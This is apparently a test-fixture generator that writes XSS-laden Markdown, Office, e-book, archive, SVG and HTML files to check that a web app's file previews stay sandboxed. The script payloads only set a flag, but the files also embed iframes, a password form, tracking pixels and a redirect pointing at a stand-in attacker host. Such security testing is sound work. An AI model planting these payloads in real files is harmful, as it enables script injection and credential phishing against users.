// Regenerates the hostile preview files next to this script, used by apps/e2e/tests/files/file-preview-xss.spec.ts.
// Run from apps/web: node src/components/files/__fixtures__/build.mjs
//
// Every payload only records that it ran, by setting `__pacaXss` on the page.
// `void` matters: a javascript: URL that returns a string replaces the page.
import { writeFileSync } from "node:fs";
import { createRequire } from "node:module";

const require = createRequire(import.meta.url);
const JSZip = require("jszip");
const { burn } = require("@kenjiuno/msgreader/lib/Burner");

const out = (name, data) => writeFileSync(new URL(name, import.meta.url), data);
const flag = (kind) => `void((window.opener||window.top).__pacaXss='${kind}')`;
const img = (kind) => `<img src="data:," onerror="${flag(kind)}">`;
const xml = (s) =>
	s.replaceAll("&", "&amp;").replaceAll("<", "&lt;").replaceAll('"', "&quot;");
const zip = async (name, files) => {
	const z = new JSZip();
	for (const [path, body] of Object.entries(files))
		z.file(path, `<?xml version="1.0" encoding="UTF-8"?>${body}`, {
			date: new Date(0),
		});
	out(name, await z.generateAsync({ type: "nodebuffer" }));
};

// ── Markdown: raw HTML ──────────────────────────────────────────────────────
out(
	"hostile.md",
	`# Release notes

Safe **bold** text and <kbd>Ctrl</kbd>.

$$E = mc^2$$

<iframe src="https://attacker.invalid/frame"></iframe>
<style>body { display: none }</style>
<form action="https://attacker.invalid/login"><input type="password" name="p"></form>
<div style="position:fixed;inset:0">overlay</div>
<a href="javascript:${flag("md")}">a link</a>
${img("md")}
`,
);

// ── Outlook message: HTML body ──────────────────────────────────────────────
const utf16 = (s) => Buffer.from(s, "utf16le");
// Copied out of Node's shared Buffer pool: burn() reads the whole ArrayBuffer.
const stream = (name, data) => ({
	name,
	type: 2,
	binaryProvider: () => new Uint8Array(data),
	length: data.length,
});
const streams = [
	// Every Outlook message has a property stream; its header is 32 bytes.
	stream("__properties_version1.0", Buffer.alloc(32)),
	stream("__substg1.0_001A001F", utf16("IPM.Note")),
	stream("__substg1.0_0037001F", utf16("Quarterly report")),
	stream(
		"__substg1.0_10130102",
		Buffer.from(
			`<p>Hello from the <b>message body</b></p>${img("msg")}` +
				`<script>${flag("msg")}</script>` +
				`<iframe srcdoc="<script>${flag("msg")}</script>"></iframe>` +
				`<a href="javascript:${flag("msg")}">a link</a>` +
				`<a href="https://example.com/">a safe link</a>` +
				`<form action="https://attacker.invalid/"><input name="p"></form>` +
				// Aimed at the app's own header: it must not reach outside the message.
				`<style>header, h2 { display: none !important }</style>`,
		),
	),
];
out(
	"hostile.msg",
	burn([
		{
			name: "Root Entry",
			type: 5,
			children: streams.map((_, i) => i + 1),
			length: 0,
		},
		...streams,
	]),
);

// ── Word: hyperlink with a script URL ───────────────────────────────────────
const RELS = "http://schemas.openxmlformats.org/package/2006/relationships";
const OFFICE =
	"http://schemas.openxmlformats.org/officeDocument/2006/relationships";
const rels = (list) =>
	`<Relationships xmlns="${RELS}">${list
		.map(
			([id, type, target, extra = ""]) =>
				`<Relationship Id="${id}" Type="${OFFICE}/${type}" Target="${target}" ${extra}/>`,
		)
		.join("")}</Relationships>`;
const types = (overrides) =>
	`<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/>${overrides
		.map(
			([part, type]) =>
				`<Override PartName="${part}" ContentType="application/vnd.openxmlformats-officedocument.${type}+xml"/>`,
		)
		.join("")}</Types>`;

await zip("hostile.docx", {
	"[Content_Types].xml": types([
		["/word/document.xml", "wordprocessingml.document.main"],
	]),
	"_rels/.rels": rels([["rId1", "officeDocument", "word/document.xml"]]),
	"word/_rels/document.xml.rels": rels([
		[
			"rId1",
			"hyperlink",
			xml(`javascript:${flag("docx")}`),
			'TargetMode="External"',
		],
	]),
	"word/document.xml": `<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="${OFFICE}"><w:body><w:p><w:r><w:t>Quarterly report</w:t></w:r></w:p><w:p><w:hyperlink r:id="rId1"><w:r><w:t>Open the appendix</w:t></w:r></w:hyperlink></w:p></w:body></w:document>`,
});

// ── Mobipocket e-book: script in the book's HTML ────────────────────────────
const book = Buffer.from(
	`<html><head></head><body><p>Chapter one of the book</p><p><a href="javascript:${flag("mobi-link")}">a link in the book</a></p><script>${flag("mobi")}</script>${img("mobi")}</body></html>`,
);
const record0 = Buffer.alloc(280);
record0.writeUInt16BE(1, 0); // no compression
record0.writeUInt32BE(book.length, 4);
record0.writeUInt16BE(1, 8); // one text record
record0.writeUInt16BE(4096, 10);
record0.write("MOBI", 16);
record0.writeUInt32BE(232, 20); // header length
record0.writeUInt32BE(2, 24); // type: book
record0.writeUInt32BE(65001, 28); // UTF-8
record0.writeUInt32BE(6, 36); // version
record0.writeUInt32BE(264, 84); // title offset
record0.writeUInt32BE(5, 88); // title length
record0.writeUInt32BE(0xffffffff, 108); // no resources
record0.writeUInt32BE(0xffffffff, 244); // no index
record0.write("Story", 264);
const pdb = Buffer.alloc(78 + 2 * 8 + 2);
pdb.write("Story", 0);
pdb.write("BOOKMOBI", 60);
pdb.writeUInt16BE(2, 76);
pdb.writeUInt32BE(pdb.length, 78);
pdb.writeUInt32BE(pdb.length + record0.length, 86);
out("hostile.mobi", Buffer.concat([pdb, record0, book]));

// ── EPUB: script in a chapter ───────────────────────────────────────────────
const XHTML = "http://www.w3.org/1999/xhtml";
const page = (body) =>
	`<html xmlns="${XHTML}" xmlns:epub="http://www.idpf.org/2007/ops"><head><title>Story</title></head><body>${body}</body></html>`;
await zip("hostile.epub", {
	"META-INF/container.xml": `<container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container"><rootfiles><rootfile full-path="content.opf" media-type="application/oebps-package+xml"/></rootfiles></container>`,
	"content.opf": `<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="id"><metadata xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:identifier id="id">hostile</dc:identifier><dc:title>Story</dc:title><dc:language>en</dc:language><meta property="dcterms:modified">2026-01-01T00:00:00Z</meta></metadata><manifest><item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/><item id="c1" href="chapter.xhtml" media-type="application/xhtml+xml" properties="scripted"/></manifest><spine><itemref idref="c1"/></spine></package>`,
	"nav.xhtml": page(
		`<nav epub:type="toc"><ol><li><a href="chapter.xhtml">Chapter one</a></li></ol></nav>`,
	),
	"chapter.xhtml": page(
		`<p>Chapter one of the book</p><p><a href="${xml(`javascript:${flag("epub-link")}`)}">a link in the chapter</a></p><script>${xml(flag("epub"))}</script><img src="data:," onerror="${xml(flag("epub"))}"/><img src="https://attacker.invalid/pixel.png"/><iframe src="https://attacker.invalid/frame"></iframe><style>header, h2 { display: none !important }</style>`,
	),
});

// ── Excel: markup in a cell and a hyperlink with a script URL ───────────────
const SHEET = "http://schemas.openxmlformats.org/spreadsheetml/2006/main";
const cell = (ref, text) =>
	`<c r="${ref}" t="inlineStr"><is><t>${xml(text)}</t></is></c>`;
await zip("hostile.xlsx", {
	"[Content_Types].xml": types([
		["/xl/workbook.xml", "spreadsheetml.sheet.main"],
		["/xl/worksheets/sheet1.xml", "spreadsheetml.worksheet"],
	]),
	"_rels/.rels": rels([["rId1", "officeDocument", "xl/workbook.xml"]]),
	"xl/workbook.xml": `<workbook xmlns="${SHEET}" xmlns:r="${OFFICE}"><sheets><sheet name="Budget" sheetId="1" r:id="rId1"/></sheets></workbook>`,
	"xl/_rels/workbook.xml.rels": rels([
		["rId1", "worksheet", "worksheets/sheet1.xml"],
	]),
	"xl/worksheets/sheet1.xml": `<worksheet xmlns="${SHEET}" xmlns:r="${OFFICE}"><sheetData><row r="1">${cell("A1", img("xlsx"))}${cell("B1", "a link")}</row></sheetData><hyperlinks><hyperlink ref="B1" r:id="rId1"/></hyperlinks></worksheet>`,
	"xl/worksheets/_rels/sheet1.xml.rels": rels([
		[
			"rId1",
			"hyperlink",
			xml(`javascript:${flag("xlsx-link")}`),
			'TargetMode="External"',
		],
	]),
});

// ── PowerPoint: a slide link with a script URL ──────────────────────────────
const PML = "http://schemas.openxmlformats.org/presentationml/2006/main";
const DML = "http://schemas.openxmlformats.org/drawingml/2006/main";
const ns = `xmlns:p="${PML}" xmlns:a="${DML}" xmlns:r="${OFFICE}"`;
const tree = `<p:nvGrpSpPr><p:cNvPr id="1" name=""/><p:cNvGrpSpPr/><p:nvPr/></p:nvGrpSpPr><p:grpSpPr/>`;
const run = (text, link = "") =>
	`<a:p><a:r><a:rPr lang="en-US" sz="2400">${link}</a:rPr><a:t>${xml(text)}</a:t></a:r></a:p>`;
await zip("hostile.pptx", {
	"[Content_Types].xml": types([
		["/ppt/presentation.xml", "presentationml.presentation.main"],
		["/ppt/slides/slide1.xml", "presentationml.slide"],
	]),
	"_rels/.rels": rels([["rId1", "officeDocument", "ppt/presentation.xml"]]),
	"ppt/presentation.xml": `<p:presentation ${ns}><p:sldIdLst><p:sldId id="256" r:id="rId1"/></p:sldIdLst><p:sldSz cx="9144000" cy="6858000"/></p:presentation>`,
	"ppt/_rels/presentation.xml.rels": rels([
		["rId1", "slide", "slides/slide1.xml"],
	]),
	"ppt/slides/slide1.xml": `<p:sld ${ns}><p:cSld><p:spTree>${tree}<p:sp><p:nvSpPr><p:cNvPr id="2" name="Text"/><p:cNvSpPr/><p:nvPr/></p:nvSpPr><p:spPr><a:xfrm><a:off x="914400" y="914400"/><a:ext cx="7315200" cy="3657600"/></a:xfrm><a:prstGeom prst="rect"><a:avLst/></a:prstGeom></p:spPr><p:txBody><a:bodyPr/>${run("Roadmap slide")}${run(img("pptx"))}${run("a link on the slide", '<a:hlinkClick r:id="rId1"/>')}</p:txBody></p:sp></p:spTree></p:cSld></p:sld>`,
	"ppt/slides/_rels/slide1.xml.rels": rels([
		[
			"rId1",
			"hyperlink",
			xml(`javascript:${flag("pptx-link")}`),
			'TargetMode="External"',
		],
	]),
});

// ── Archive: a web page inside, opened from the listing ─────────────────────
const inside = new JSZip();
inside.file(
	"page.html",
	`<!doctype html><p>Page in the archive</p><script>${flag("zip")}</script>${img("zip")}<img src="https://attacker.invalid/pixel.png">`,
	{ date: new Date(0) },
);
out("hostile.zip", await inside.generateAsync({ type: "nodebuffer" }));

// ── SVG and HTML: script in the document itself ─────────────────────────────
out(
	"hostile.svg",
	`<svg xmlns="http://www.w3.org/2000/svg" width="300" height="60" onload="${xml(flag("svg"))}"><script>${xml(flag("svg"))}</script><image href="https://attacker.invalid/pixel.png"/><text x="10" y="35">Diagram</text></svg>
`,
);
out(
	"hostile.html",
	`<!doctype html><p>Web page body</p><script>${flag("html")}</script>${img("html")}<img src="https://attacker.invalid/pixel.png"><meta http-equiv="refresh" content="0;url=https://attacker.invalid/">
`,
);
